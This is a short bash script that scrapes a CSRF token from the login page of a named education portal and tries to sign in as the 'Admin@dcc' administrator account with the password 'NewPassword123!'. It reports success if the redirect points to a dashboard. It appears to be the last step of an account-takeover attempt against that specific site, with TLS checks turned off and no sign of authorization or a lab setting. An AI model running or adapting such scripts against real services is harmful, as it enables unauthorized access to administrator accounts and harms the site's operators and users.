#!/bin/bash
# Final test - Try to login as Admin@dcc with NewPassword123!

BASE_URL="https://portal.cloudcampus24.com"
LOGIN_URL="${BASE_URL}/UserAuth/Login"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
NC='\033[0m'

printf "${YELLOW}[*] Testing Admin@dcc login with NewPassword123!${NC}\n"

csrf=$(curl -s -k "${LOGIN_URL}" | grep -o '__RequestVerificationToken.*value="[^"]*"' | \
    grep -o 'value="[^"]*"' | cut -d'"' -f2)

response=$(curl -s -i -k -X POST \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=Admin@dcc&Password=NewPassword123!&__RequestVerificationToken=${csrf}" \
    "$LOGIN_URL")

location=$(echo "$response" | grep -i "^Location:" | cut -d' ' -f2 | tr -d '\r\n')

if [ "$location" = "/" ] || [ "$location" = "/Home" ] || [ "$location" = "/Dashboard" ]; then
    printf "${GREEN}[!!!] SUCCESS! Admin password is: NewPassword123!${NC}\n"
else
    printf "${RED}[-] Password NewPassword123! did not work${NC}\n"
    printf "${YELLOW}Location: $location${NC}\n"
fi
